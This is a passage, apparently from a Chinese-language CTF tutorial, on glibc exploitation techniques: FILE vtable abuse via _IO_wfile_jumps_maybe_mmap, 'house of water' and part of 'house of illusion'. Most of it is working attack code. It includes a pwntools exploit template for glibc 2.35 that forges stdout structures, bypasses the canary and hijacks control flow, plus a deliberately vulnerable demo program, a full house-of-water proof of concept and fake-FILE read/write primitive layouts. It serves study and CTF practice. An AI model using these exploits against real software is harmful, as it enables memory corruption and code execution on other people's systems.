      && S_ISREG (st.st_mode) && st.st_size != 0
      /* Limit the file size to 1MB for 32-bit machines.  */
      && (sizeof (ptrdiff_t) > 4 || st.st_size < 1*1024*1024)
      /* Sanity check.  */
      && (fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size))
    {
      /* Try to map the file.  */
      void *p;
      ... 这里主要就是做了mmap
    }

  /* We couldn't use mmap, so revert to the vanilla file operations.  */

  if (fp->_mode <= 0)
    _IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps;
  else
    _IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps;
  fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
}
```

这个函数有一个关键的`_IO_SYSSTAT`调用，以及，在这个函数最后会恢复FILE和`_wide_data`的虚表

整理一下可以知道，如果一个FILE进入了函数`_IO_wfile_underflow_maybe_mmap`，那么他将会运行如下的流程

1. `_IO_SYSSTAT(fp, &st)`调用虚表，传入栈指针
2. decide_maybe_mmap函数结束，恢复两个虚表
3. `_IO_UNDERFLOW (fp)`调用虚表
4. `_IO_WUNDERFLOW (fp)`调用虚表

以及补充的条件

在`_IO_file_jumps`虚表的`_IO_UNDERFLOW`函数中

```c
count = _IO_SYSREAD (fp, fp->_IO_buf_base,
       fp->_IO_buf_end - fp->_IO_buf_base);
```

这一步，三个参数都可控，也就是可以写入任意地址

最后我们需要补充一下`IO_jump_t`结构体的全貌

```
/* offset      |    size */  type = struct _IO_jump_t {
/* 0x0000      |  0x0008 */    size_t __dummy;
/* 0x0008      |  0x0008 */    size_t __dummy2;
/* 0x0010      |  0x0008 */    _IO_finish_t __finish;
/* 0x0018      |  0x0008 */    _IO_overflow_t __overflow;
/* 0x0020      |  0x0008 */    _IO_underflow_t __underflow;
/* 0x0028      |  0x0008 */    _IO_underflow_t __uflow;
/* 0x0030      |  0x0008 */    _IO_pbackfail_t __pbackfail;
/* 0x0038      |  0x0008 */    _IO_xsputn_t __xsputn;
/* 0x0040      |  0x0008 */    _IO_xsgetn_t __xsgetn;
/* 0x0048      |  0x0008 */    _IO_seekoff_t __seekoff;
/* 0x0050      |  0x0008 */    _IO_seekpos_t __seekpos;
/* 0x0058      |  0x0008 */    _IO_setbuf_t __setbuf;
/* 0x0060      |  0x0008 */    _IO_sync_t __sync;
/* 0x0068      |  0x0008 */    _IO_doallocate_t __doallocate;
/* 0x0070      |  0x0008 */    _IO_read_t __read;
/* 0x0078      |  0x0008 */    _IO_write_t __write;
/* 0x0080      |  0x0008 */    _IO_seek_t __seek;
/* 0x0088      |  0x0008 */    _IO_close_t __close;
/* 0x0090      |  0x0008 */    _IO_stat_t __stat;
/* 0x0098      |  0x0008 */    _IO_showmanyc_t __showmanyc;
/* 0x00a0      |  0x0008 */    _IO_imbue_t __imbue;

                               /* total size (bytes):  168 */
                             }
```

### 第一次猜想

在printf和puts函数中，最后会调用stdout的`__xsputn`虚表的入口

如果我们使得`__xsputn`的偏移直接指向`__underflow`呢？

那么就会得到如下的偏移

```
__xsputn -> __underflow
__stat   -> __write
```

此时，修改stdout的虚表为`_IO_wfile_jumps_maybe_mmap-0x18`

在上述调用过程中`_IO_SYSSTAT(fp, &st)`这个函数就会变成`write(fp, &st, ??)`

如果我们能够控制rdx就好了，这里就能做到栈数据泄露

### rdx的控制

很遗憾，在上述函数过程中，并没有涉及rdx的操作(注: 以Ubuntu GLIBC 2.35-0ubuntu3.1为例，后文相同)

能够控制的也就只有后续调用的`_IO_UNDERFLOW (fp)`中的`_IO_SYSREAD (fp, fp->_IO_buf_base,fp->_IO_buf_end - fp->_IO_buf_base);`可以控制，由于`decide_maybe_mmap`会强制恢复虚表，所以这里我们不用担心篡改虚表带来的影响

如果rdx不可控直接执行`write(fp, &st, ??)`会怎么样，返回0或者非0

那么回到`decide_maybe_mmap`

```c
if (_IO_SYSSTAT (fp, &st) == 0
    && S_ISREG (st.st_mode) && st.st_size != 0
...
   && (fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size))
  {
...
  }
```

这里判断，如果`_IO_SYSSTAT (fp, &st)`返回0，那么直接就不会进入if，如果返回不为0，我们看看`S_ISREG`的定义

```c
#define	__S_ISTYPE(mode, mask)	(((mode) & __S_IFMT) == (mask))
#define	S_ISREG(mode)	 __S_ISTYPE((mode), __S_IFREG)
```

不必关注详细的值，这里可以看到最后判断采用的是==判断，由于栈上数据的限制，这里通过判断的概率不高

以及还有`st.st_size != 0`判断，在没有正确执行stat逻辑，栈维持原貌的情况下，这个if通过概率不高

如果还高，可以控制`fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size`为假即可

那么就能顺利的执行完`decide_maybe_mmap`，并且**保留伪造的fp内容没有任何变动**

接下来就是调用`_IO_file_jumps`虚表的`_IO_UNDERFLOW`，操作执行read

这里，我们可以设置，注意fake_file_start就是我们当前控制的fp地址

```c
_IO_buf_base = fake_file_start
_IO_buf_end  = fake_file_start + 0x1c8 // 这里的1c8包括了widedata的长度
```

那么，这里我们就能再次重新复写fake，并扩大可控长度，widedata都可控了

回到上面执行流程，接下来就会执行`_IO_WUNDERFLOW (fp)`这个虚表函数了

然而，上述我们通过underflow重新控制了fp，也就是接下来的这个虚表函数，我们也是可控的

这里我们控制为

```c
_IO_WUNDERFLOW(fp) -> _IO_wfile_underflow_maybe_mmap
```

### 回到起点

我们再次回到了起点，但是这次不一样了

在上一个小节，其实我们已经控制了rdx，因为`_IO_SYSREAD (fp, fp->_IO_buf_base,fp->_IO_buf_end - fp->_IO_buf_base);`的第三个参数

```
rdx = fp->_IO_buf_end - fp->_IO_buf_base
```

此时，此时我们依然有这四个执行流程

1. `_IO_SYSSTAT(fp, &st)`调用虚表，传入栈指针
2. decide_maybe_mmap函数结束，恢复两个虚表
3. `_IO_UNDERFLOW (fp)`调用虚表
4. `_IO_WUNDERFLOW (fp)`调用虚表

不同的是，此时`_IO_SYSSTAT(fp, &st)`可以被指向任意的虚表函数，因为在第二次控制fp的时候，我们又一次覆写了FILE的vtable

那么此时我们就可以控制

```c
_IO_SYSSTAT(fp, &st) -> _IO_new_file_read(fp, &st, rdx)
```

我们已经成功完成了栈溢出

### 还有高手？Canary

很不幸，decide_maybe_mmap函数开启了canary，我们没办法在没有泄露栈的情况下，完成栈溢出

由于fileno的设置，无法完成write(1,stack,rdx)的操作，真的没有办法的了吗

那么接下来，有请`_IO_default_xsputn`和`_IO_default_xsgetn`

阅读这两个函数源码

```c
size_t
_IO_default_xsgetn (FILE *fp, void *data, size_t n)
{
  size_t more = n;
  char *s = (char*) data;
  for (;;)
    {
      /* Data available. */
      if (fp->_IO_read_ptr < fp->_IO_read_end)
	{
	  size_t count = fp->_IO_read_end - fp->_IO_read_ptr;
	  if (count > more)
	    count = more;
	  if (count > 20)
	    {
	      s = __mempcpy (s, fp->_IO_read_ptr, count);
	      fp->_IO_read_ptr += count;
	    }
	  else if (count)
	    {
	      char *p = fp->_IO_read_ptr;
	      int i = (int) count;
	      while (--i >= 0)
		*s++ = *p++;
	      fp->_IO_read_ptr = p;
	    }
	    more -= count;
	}
      if (more == 0 || __underflow (fp) == EOF)
	break;
    }
  return n - more;
}

size_t
_IO_default_xsputn (FILE *f, const void *data, size_t n)
{
  const char *s = (char *) data;
  size_t more = n;
  if (more <= 0)
    return 0;
  for (;;)
    {
      /* Space available. */
      if (f->_IO_write_ptr < f->_IO_write_end)
	{
	  size_t count = f->_IO_write_end - f->_IO_write_ptr;
	  if (count > more)
	    count = more;
	  if (count > 20)
	    {
	      f->_IO_write_ptr = __mempcpy (f->_IO_write_ptr, s, count);
	      s += count;
	    }
	  else if (count)
	    {
	      char *p = f->_IO_write_ptr;
	      ssize_t i;
	      for (i = count; --i >= 0; )
		*p++ = *s++;
	      f->_IO_write_ptr = p;
	    }
	  more -= count;
	}
      if (more == 0 || _IO_OVERFLOW (f, (unsigned char) *s++) == EOF)
	break;
      more--;
    }
  return n - more;
}
```

可以知道，这是对于fp内的缓冲区的操作，可以关注到的是这里函数内有两个关键的部分

```c
_IO_default_xsgetn (FILE *fp, void *data, size_t n)
    ==> __mempcpy(data, fp->_IO_read_ptr, n);
_IO_default_xsputn (FILE *f, const void *data, size_t n)
    ==> __mempcpy (f->_IO_write_ptr, data, n);
```

如果能够保证

```c
fp->_IO_read_end - fp->_IO_read_ptr == n
f->_IO_write_end - f->_IO_write_ptr == n
```

就不会进入`__underflow`和`_IO_OVERFLOW`降低其他函数的干扰

这个时候就能衍生出一个大胆的想法，如果我们先将栈复制一份到可控的区域，再通过偏移写入，最后再拷贝回到栈内，那么我们就能完美的绕过canary并且，并不需要泄露canary

![](./images/06.webp)

## 模板

相关偏移为Ubuntu GLIBC 2.35-0ubuntu3.1版本glibc

```py
from pwn import *
context.log_level = 'debug'
context.arch = 'amd64'

tob = lambda x: str(x).encode()
io = process("./demo")

io.recvuntil(b"[+] printf: ")
printf_addr = int(io.recvuntil(b"\n", drop=True), 16)
log.success(f"printf_addr: {printf_addr:#x}")

def add(size):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"size> ", tob(size))

def write(addr, size, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"size> ", tob(size))
    io.sendlineafter(b"addr> ", tob(addr))
    io.sendafter(b"content> ", content)

def leave():
    io.sendlineafter(b"> ", b"3")

libc = ELF("./libc.so.6", checksec=False)
libc_base = printf_addr - libc.symbols["printf"]
libc.address = libc_base
log.success(f"libc_base: {libc_base:#x}")

_IO_wfile_jumps_maybe_mmap = libc.address + 0x215f40
log.success(f"_IO_wfile_jumps_maybe_mmap: {_IO_wfile_jumps_maybe_mmap:#}")
_IO_str_jumps = libc.address + 0x2166c0
log.success(f"_IO_str_jumps: {_IO_str_jumps:#}")
_IO_default_xsputn = _IO_str_jumps + 0x38
_IO_default_xsgetn = _IO_str_jumps + 0x40

# 此处直接修改_IO_2_1_stdout_内容
write(libc.symbols["_IO_2_1_stdout_"], 0xe0, flat({
    0x0: 0x8000, # disable lock
    0x38: libc.symbols["_IO_2_1_stdout_"], # _IO_buf_base
    0x40: libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
    0x70: 0, # _fileno
    0xa0: libc.symbols["_IO_2_1_stdout_"] + 0x100, # +0xe0可写即可
    0xc0: p32(0xffffffff), # _mode < 0
    0xd8: _IO_wfile_jumps_maybe_mmap - 0x18,
}, filler=b"\x00"))

# 拷贝栈上数据到可控地址，这里拷贝到_IO_2_1_stdout_的上方，方便下次写入顺便完成fp第三次控制
io.send(flat({
    0x8: libc.symbols["_IO_2_1_stdout_"], # 需要可写地址

    0x38: libc.symbols["_IO_2_1_stdout_"] - 0x1c8 + 0xc8, # _IO_buf_base
    0x40: libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
    0xa0: libc.symbols["_IO_2_1_stdout_"] + 0xe0,
    0xc0: p32(0xffffffff),

    0xd8: _IO_default_xsputn - 0x90, # vtable
    0x28: libc.symbols["_IO_2_1_stdout_"] - 0x1c8, # _IO_write_ptr
    0x30: libc.symbols["_IO_2_1_stdout_"], # _IO_write_end

    0xe0: {
        0xe0: _IO_wfile_jumps_maybe_mmap
    }
}, filler=b"\x00"))

# 最后这里就可以劫持执行流到0xdeadbeaf了
io.send(flat({
    0: 0xdeadbeaf, # retn
    0x1c8-0xc8: {
        0x38: libc.symbols["_IO_2_1_stdout_"] - 0x1c8 + 0xc8, # _IO_buf_base
        0x40: libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
        0xa0: libc.symbols["_IO_2_1_stdout_"] + 0xe0,
        0xc0: p32(0xffffffff),

        0xd8: _IO_default_xsgetn - 0x90, # vtable
        0x08: libc.symbols["_IO_2_1_stdout_"] - 0x1c8, # _IO_read_ptr
        0x10: libc.symbols["_IO_2_1_stdout_"] + (0x1c8 - 0xc8), # _IO_read_end

        0xe0: {
            0xe0: _IO_wfile_jumps_maybe_mmap
        }
}
}, filler=b"\x00"))

io.interactive()
```

demo程序

```c
// gcc demo.c -o demo
#include<stdio.h>

int main(){
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    setbuf(stderr, 0);
    int c;
    printf("[+] printf: %p\n", &printf);
    while (1) {
        puts(
            "1. add heap.\n"
            "2. write libc.\n"
            "3. exit");
            printf("> "
        );
        scanf("%d", &c);
        if(c == 1) {
            int size;
            printf("size> ");
            scanf("%d", &size);
            char *p = malloc(size);
            printf("[+] done %p\n", p);
            printf("content> ");
            read(0, p, size);
        } else if(c == 2){
            size_t addr, size;
            printf("size> ");
            scanf("%lld", &size);
            printf("addr> ");
            scanf("%lld", &addr);
            printf("content> ");
            read(0, (char*)addr, size);
        } else {
            break;
        }
    }
}
```

# house of water

## 概要

**简介:**

**利用条件:**

- 可以写一个被释放的chunk
- 程序可以申请适当大小的堆块

**利用效果:**能够在 tcache 的链表上留下 libc 的相关地址，并将其申请出来

**有效版本:**ALL

## 原理

### demo

```c
#include <stdio.h>
#include <stdlib.h>
#include <assert.h>

/*
 * House of Water is a technique for converting a Use-After-Free (UAF) vulnerability into a t-cache
 * metadata control primitive, with the added benefit of obtaining a free libc pointer in the
 * t-cache metadata as well.
 *
 * NOTE: This requires 4 bits of bruteforce if the primitive is a write primitive, as the LSB will
 * contain 4 bits of randomness. If you can increment integers, no brutefore is required.
 *
 * By setting the count of t-cache entries 0x3e0 and 0x3f0 to 1, a "fake" heap chunk header of
 * size "0x10001" is created.
 *
 * This fake heap chunk header happens to be positioned above the 0x20 and 0x30 t-cache linked
 * address entries, enabling the creation of a fully functional fake unsorted-bin entry.
 *
 * The correct size should be set for the chunk, and the next chunk's prev-in-use bit
 * must be 0. Therefore, from the fake t-cache metadata chunk+0x10000, the appropriate values
 * should be written.
 *
 * Finally, due to the behavior of allocations from unsorted-bins, once t-cache metadata control
 * is achieved, a libc pointer can also be inserted into the metadata. This allows the libc pointer
 * to be ready for allocation as well.
 *
 * Technique / house by @udp_ctf - Water Paddler / Blue Water
 */

void dump_memory(void *addr, unsigned long count) {
	for (unsigned int i = 0; i < count*16; i += 16) {
		printf("0x%016lx\t\t0x%016lx  0x%016lx\n", (unsigned long)(addr+i), *(long *)(addr+i), *(long *)(addr+i+0x8));
	}
}

int main(void) {
	// Dummy variable
	void *_ = NULL;

	// Prevent _IO_FILE from buffering in the heap
	setbuf(stdin, NULL);
	setbuf(stdout, NULL);
	setbuf(stderr, NULL);

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 1           |");
	puts("\t==============================");
	puts("\n");

	// Step 1: Allocate a 0x3d8 and a 0x3e8 to set their respective t-cache counts to 1,
	// effectively inserting 0x10001 in to the t-cache above the 0x20 and 0x30 t-cache
	// addresses.
	puts("Allocate and free a chunk in 0x3e0 and 0x3f0 t-caches. This sets both");
	puts("their t-cache entry counts to 1 and creates a fake 0x10001 header:");

	void *fake_size_lsb = malloc(0x3d8);
	void *fake_size_msb = malloc(0x3e8);
	puts("\t- chunks:");
	printf("\t\t* Entry 0x3e0 @ %p\n", fake_size_lsb);
	printf("\t\t* Entry 0x3f0 @ %p\n", fake_size_msb);
	free(fake_size_lsb);
	free(fake_size_msb);
	puts("");

	// This is just to make a pointer to the t-cache metadata for later.
	void *metadata = (void *)((long)(fake_size_lsb) & ~(0xfff));

	puts("The t-cache metadata will now have the following entry counts:");
	dump_memory(metadata+0x70, 3);
	puts("");

	// Make allocations to free later such that we can exhaust the 0x90 t-cache
	puts("Allocate 7 0x88 chunks needed to fill out the 0x90 t-cache at a later time");
	void *x[7];
	for (int i = 0; i < 7; i++) {
		x[i] = malloc(0x88);
	}
	puts("");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 2           |");
	puts("\t==============================");
	puts("\n");

	// Step 2: Create the unsorted bins linked list, used for hijacking at a later time
	puts("Now, allocate three 0x90 chunks with guard chunks in between. This prevents");
	puts("chunk-consolidation and sets our target for the house of water attack.");
	puts("\t- chunks:");

	void *unsorted_start = malloc(0x88);
	printf("\t\t* unsorted_start\t@ %p\n", unsorted_start);
	_ = malloc(0x18); // Guard chunk

	puts("\t\t* /guard/");

	void *unsorted_middle = malloc(0x88);
	printf("\t\t* unsorted_middle\t@ %p\n", unsorted_middle);
	_ = malloc(0x18); // Guard chunk

	puts("\t\t* /guard/");

	void *unsorted_end = malloc(0x88);
	printf("\t\t* unsorted_end\t\t@ %p\n", unsorted_end);
	_ = malloc(0x18); // Guard chunk

	puts("\t\t* /guard/");

	puts("");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 3           |");
	puts("\t==============================");
	puts("\n");

	// Step 3: Satisfy the conditions for a free'd chunk, namely having the correct size at the end of the chunk and
	// a size field next to it having it's prev-in-use bit set to 0
	puts("Make an allocation to reach the end of the faked chunk");

	_ = malloc(0xf000);		  // Padding
	void *end_of_fake = malloc(0x18); // Metadata chunk

	puts("\t- chunks:");
	printf("\t\t* padding\t\t@ %p\n", _);
	printf("\t\t* end of fake\t\t@ %p\n", end_of_fake);
	puts("");

	puts("Write the correct metadata to the chunk to prevent libc from failing checks:");
	printf("\t*%p = 0x10000\n", end_of_fake);
	*(long *)end_of_fake = 0x10000;
	printf("\t*%p = 0x20\n", end_of_fake+8);
	*(long *)(end_of_fake+0x8) = 0x20;
	puts("");

	puts("Creating the following setup:");
	puts("");
	dump_memory(end_of_fake, 1);
	puts("");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 4           |");
	puts("\t==============================");
	puts("\n");

	// Step 4: Free t-cache entries
	puts("Fill up the 0x90 t-cache with the chunks allocated from earlier by freeing them.");
	puts("By doing so, the next time a 0x88 chunk is free'd, it ends up in the unsorted-bin");
	puts("instead of the t-cache or small-bins.");
	for (int i = 0; i < 7; i++) {
		free(x[i]);
	}
	puts("\n");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 5           |");
	puts("\t==============================");
	puts("\n");

	// Step 5: Create a 0x20 and a 0x30 t-cache entry which overlaps unsorted_start and unsorted_end.
	// By doing this, we can blindly fake a FWD and BCK pointer in the t-cache metadata!

	puts("Here comes the trickiest part!\n");

	puts("We essentially want a pointer in the 0x20 t-cache metadata to act as a FWD\n"
	"pointer and a pointer in the 0x30 t-cache to act as a BCK pointer.");
	puts("We want it such that it points to the chunk header of our unsorted bin entries,\n"
	"and not at the chunk itself which is common for t-cache.\n");

	puts("Using a technique like house of botcake or a stronger arb-free primitive, free a");
	puts("chunk such that it overlaps with the header of unsorted_start and unsorte_end.");
	puts("");

	puts("It should look like the following:");
	puts("");

	puts("unsorted_start:");
	printf("0x%016lx\t\t0x%016lx  0x%016lx  <-- tcachebins[0x30][0/1], unsortedbin[all][0]\n", (unsigned long)(unsorted_start-0x10), *(long *)(unsorted_start-0x10), *(long *)(unsorted_start-0x8));
	dump_memory(unsorted_start, 2);
	puts("");

	puts("unsorted_end:");
	printf("0x%016lx\t\t0x%016lx  0x%016lx  <-- tcachebins[0x20][0/1], unsortedbin[all][2]\n", (unsigned long)(unsorted_end-0x10), *(long *)(unsorted_end-0x10), *(long *)(unsorted_end-0x8));
	dump_memory(unsorted_end, 2);

	puts("\n");
	puts("If you want to see a blind example using only double free, see the following chal: ");
	puts("https://github.com/UDPctf/CTF-challenges/tree/main/Potluck-CTF-2023/Tamagoyaki");
	puts("\n");

	puts("For the sake of simplicity, let's just simulate an arbitrary free primitive.");
	puts("\n");

	puts("--------------------");
	puts("|      PART 1      |");
	puts("--------------------");
	puts("\n");

	// Step 5 part 1:
	puts("Write 0x31 above unsorted_start to enable its freeing into the 0x30 t-cache.");
	printf("\t*%p-0x18 = 0x31\n", unsorted_start);
	*(long*)(unsorted_start-0x18) = 0x31;
	puts("");

	puts("This creates a 0x31 entry just above unsorted_start, which looks like the following:");
	dump_memory(unsorted_start-0x20, 3);
	puts("");

	printf("Free the faked 0x31 chunk @ %p\n", unsorted_start-0x10);
	free(unsorted_start-0x10); // Create a fake FWD
	puts("");

	puts("Finally, because of the meta-data created by free'ing the 0x31 chunk, we need to");
	puts("restore the original header of the unsorted_start chunk by restoring the 0x91 header:");
	printf("\t*%p-0x8 = 0x91\n", unsorted_start);
	*(long*)(unsorted_start-0x8) = 0x91;
	puts("");

	puts("Now, let's do the same for unsorted_end except using a 0x21 faked chunk.");
	puts("");

	puts("--------------------");
	puts("|      PART 2      |");
	puts("--------------------");
	puts("\n");

	// Step 5 part 2:
	puts("Write 0x21 above unsorted_end, such that it can be free'd in to the 0x20 t-cache:");
	printf("\t*%p-0x18 = 0x21\n", unsorted_end);
	*(long*)(unsorted_end-0x18) = 0x21;
	puts("");

	puts("This creates a 0x21 just above unsorted_end, which looks like the following:");
	dump_memory(unsorted_end-0x20, 3);
	puts("");

	printf("Free the faked 0x21 chunk @ %p\n", unsorted_end-0x10);
	free(unsorted_end-0x10); // Create a fake BCK
	puts("");

	puts("restore the original header of the unsorted_end chunk by restoring the 0x91 header:");
	printf("\t*%p-0x8 = 0x91\n", unsorted_end);
	*(long*)(unsorted_end-0x8) = 0x91;
	puts("");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 6           |");
	puts("\t==============================");
	puts("\n");

	// Step 6: Create the unsorted bin list
	puts("Now, let's free the unsorted bin entries!");

	puts("\t> free(unsorted_end);");
	free(unsorted_end);

	puts("\t> free(unsorted_middle);");
	free(unsorted_middle);

	puts("\t> free(unsorted_start);");
	free(unsorted_start);

	puts("\n");

	// Show the setup as is

	puts("At this point, our heap looks something like this:");

	printf("\t- Unsorted bin:\n");
	puts("\t\tunsorted_start <--> unsorted_middle <--> unsorted_end");
	printf("\t\t%p <--> %p <--> %p\n", unsorted_start-0x10, unsorted_middle-0x10, unsorted_end-0x10);

	printf("\t- 0x20 t-cache:\n");
	printf("\t\t* 0x%lx\n", *(long*)(metadata+0x90));
	printf("\t- 0x30 t-cache\n");
	printf("\t\t* 0x%lx\n", *(long*)(metadata+0x98));
	puts("");

	puts("The fake chunk in the t-cache will look like the following:");
	dump_memory(metadata+0x70, 4);
	puts("");

	puts("We can now observe that the 0x30 t-cache points to unsorted_start and 0x20 t-cache points to ");
	puts("unsorted_end, which is what we need to fake an unsorted-bin entry and hijack unsorted_middle.");

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 7           |");
	puts("\t==============================");
	puts("\n");

	// Step 7: Overwrite LSB of unsorted_start and unsorted_end to point to the fake t-cache metadata chunk
	puts("Finally, all there is left to do is simply overwrite the LSB of unsorted_start FWD-");
	puts("and BCK pointer for unsorted_end to point to the faked t-cache metadata chunk.");
	puts("");

	/* VULNERABILITY */
	printf("\t- unsorted_start:\n");
	printf("\t\t*%p = %p\n", unsorted_start, metadata+0x80);
	*(unsigned long *)unsorted_start = (unsigned long)(metadata+0x80);
	puts("");

	printf("\t- unsorted_end:\n");
	printf("\t\t*%p = %p\n", unsorted_end, metadata+0x80);
	*(unsigned long *)(unsorted_end+0x8) = (unsigned long)(metadata+0x80);
	puts("");
	/* VULNERABILITY */

	puts("At this point, the unsorted bin will look like the following:");
	puts("");

	puts("\t- unsorted bin:");
	printf("\t\t unsorted_start <--> metadata chunk <--> unsorted_end\n");
	printf("\t\t %p\t     %p      %p\n", unsorted_start, metadata+0x80, unsorted_end);

	puts("\n");
	puts("\t==============================");
	puts("\t|           STEP 8           |");
	puts("\t==============================");
	puts("\n");

	// Step 8: allocate to win
	puts("Now, simply just allocate a chunk that's within the 0x10000 range");
	puts("to allocate from the faked chunk. As an example, we will allocate a 0x288:");

	puts("\t- 0x288 chunk:");

	// Next allocation *could* be our faked chunk!
	void *meta_chunk = malloc(0x288);

	printf("\t\tNew chunk\t @ %p\n", meta_chunk);
	printf("\t\tt-cache metadata @ %p\n", metadata);
	assert(meta_chunk == (metadata+0x90));
	puts("");

	puts("\n");
	puts("\t==============================");
	puts("\t|           BONUS!           |");
	puts("\t==============================");
	puts("\n");

	// BONUS!
	puts("Whilst the primary goal of this house is to provide a leakless way");
	puts("to gain t-cache control by overwriting LSB, a nice bonus is the free LIBC");
	puts("pointer we get as an added bonus to the method!");
	puts("");

	puts("This is what the t-cache metadata will look like after we allocated the");
	puts("t-cache metadata chunk:");
	dump_memory(metadata+0x70, 4);
	puts("");

	puts("Notice how the 0x20 and 0x30 t-cache now contains a libc pointer to the main_arena.");
}
```

# house of illusion

## 概要

**简介:**基于io的任意读写原语

**利用条件:**

1. 已知glibc基地址
2. 可控的已知地址（可写入内容构造fake file）
3. 需要一次libc内任意地址写可控地址
4. 程序能正常退出或者通过exit()退出

**利用效果:**任意地址读写

**有效版本:**ALL

## 原理

### 任意写

原先打`io`利用的:

```
vtable->__overflow((FILE *)chain, -1)
```

也就是调用了`_IO_new_file_overflow`，在这个函数中存在：

```c
if ( ch_0 == -1 )
{
  return IO_new_do_write(f, f->_IO_write_base, f->_IO_write_ptr - f->_IO_write_base);
}
int __fastcall _IO_new_do_write(FILE_0 *fp, const char *data, size_t to_do)
{
  if ( !to_do )
    return 0;
  if ( to_do == new_do_write(fp, data, to_do) )
    return 0;
  return -1;
}
new_do_write`可以调用`_vtables + 0x78`的函数，也就是`_IO_new_file_write
size_t __fastcall new_do_write(FILE_0 *fp, const char *data, size_t to_do)
{
  __int64 v5; // r12
  __int64 v6; // rax
  size_t v7; // r12
  unsigned __int16 cur_column; // di
  char *IO_buf_base; // rax
  __int64 v11; // r12
  __off64_t v12; // rax

  if ( (fp->_flags & 0x1000) != 0 )
  {
    fp->_offset = -1LL;
  }
  else if ( fp->_IO_read_end != fp->_IO_write_base )
  {
    v11 = *(_QWORD *)&fp[1]._flags;
    if ( (unsigned __int64)(v11 - (_QWORD)_io_vtables) > 0x92F )
      IO_vtable_check();
    v12 = (*(__int64 (__fastcall **)(FILE_0 *, signed __int64, __int64))(v11 + 0x80))(
            fp,
            fp->_IO_write_base - fp->_IO_read_end,
            1LL);
    if ( v12 == -1 )
      return 0LL;
    fp->_offset = v12;
  }
  v5 = *(_QWORD *)&fp[1]._flags;
  if ( (unsigned __int64)(v5 - (_QWORD)_io_vtables) > 0x92F )
    IO_vtable_check();
  v6 = (*(__int64 (__fastcall **)(FILE_0 *, const char *, size_t))(v5 + 0x78))(fp, data, to_do);
  v7 = v6;
  cur_column = fp->_cur_column;
  if ( cur_column && v6 )
    fp->_cur_column = _GI__IO_adjust_column(cur_column - 1, data, v6) + 1;
  IO_buf_base = fp->_IO_buf_base;
  fp->_IO_read_base = IO_buf_base;
  fp->_IO_read_ptr = IO_buf_base;
  fp->_IO_read_end = IO_buf_base;
  fp->_IO_write_ptr = IO_buf_base;
  fp->_IO_write_base = IO_buf_base;
  if ( fp->_mode > 0 || (fp->_flags & 0x202) == 0 )
    IO_buf_base = fp->_IO_buf_end;
  fp->_IO_write_end = IO_buf_base;
  return v7;
}
_IO_new_file_write`就实现了真正的`write
ssize_t __fastcall IO_new_file_write(FILE_0 *f, const void *data, ssize_t n)
{
  signed __int64 v5; // rbx
  ssize_t v6; // rax
  ssize_t result; // rax
  __off64_t offset; // rdx

  v5 = n;
  while ( v5 > 0 )
  {
    if ( (f->_flags2 & 2) != 0 )
      v6 = _GI___write_nocancel(f->_fileno, data, v5);
    else
      v6 = _GI___libc_write(f->_fileno, data, v5);
    if ( v6 < 0 )
    {
      f->_flags |= 0x20u;
      break;
    }
    v5 -= v6;
    data = (char *)data + v6;
  }
  result = n - v5;
  offset = f->_offset;
  if ( offset >= 0 )
    f->_offset = result + offset;
  return result;
}
```

从而可以构造`write primitive`

```
fake_io_write = fit({
    0x00: 0x8000 | 0x800 | 0x1000, #_flags
    0x20: write_addr, #_IO_write_base
    0x28: write_addr + len, #_IO_write_ptr
    0x68: next_FILE, #_chain
    0x70: 1, # _fileno
    0xc0: 0, #_modes
    0xd8: _IO_file_jumps, #_vtables
}, filler=b'\x00')
```

### 任意读

`read primitive`需要知道`_IO_file_jumps`长啥样

```
00:0000│  0x7ffff7dbe450 (_IO_file_jumps) ◂— 0x0
01:0008│  0x7ffff7dbe458 (_IO_file_jumps+8) ◂— 0x0
02:0010│  0x7ffff7dbe460 (_IO_file_jumps+16) —▸ 0x7ffff7c78739 (__SI_IO_new_file_finish_3) ◂— endbr64 <-
03:0018│  0x7ffff7dbe468 (_IO_file_jumps+24) —▸ 0x7ffff7c791c3 (__SI_IO_new_file_overflow_8) ◂— endbr64  <-
04:0020│  0x7ffff7dbe470 (_IO_file_jumps+32) —▸ 0x7ffff7c78df2 (__SI_IO_new_file_underflow_10) ◂— endbr64
05:0028│  0x7ffff7dbe478 (_IO_file_jumps+40) —▸ 0x7ffff7c7ae8f (_IO_default_uflow) ◂— endbr64
06:0030│  0x7ffff7dbe480 (_IO_file_jumps+48) —▸ 0x7ffff7c7bc72 (_IO_default_pbackfail) ◂— endbr64
07:0038│  0x7ffff7dbe488 (_IO_file_jumps+56) —▸ 0x7ffff7c79b8f (__SI_IO_new_file_xsputn_12) ◂— endbr64
08:0040│  0x7ffff7dbe490 (_IO_file_jumps+64) —▸ 0x7ffff7c79d53 (__GI__IO_file_xsgetn) ◂— endbr64
09:0048│  0x7ffff7dbe498 (_IO_file_jumps+72) —▸ 0x7ffff7c794d7 (__SI_IO_new_file_seekoff_9) ◂— endbr64
0a:0050│  0x7ffff7dbe4a0 (_IO_file_jumps+80) —▸ 0x7ffff7c7b18d (_IO_default_seekpos) ◂— endbr64
0b:0058│  0x7ffff7dbe4a8 (_IO_file_jumps+88) —▸ 0x7ffff7c78d38 (__SI_IO_new_file_setbuf_6) ◂— endbr64
0c:0060│  0x7ffff7dbe4b0 (_IO_file_jumps+96) —▸ 0x7ffff7c7939a (__SI_IO_new_file_sync_7) ◂— endbr64
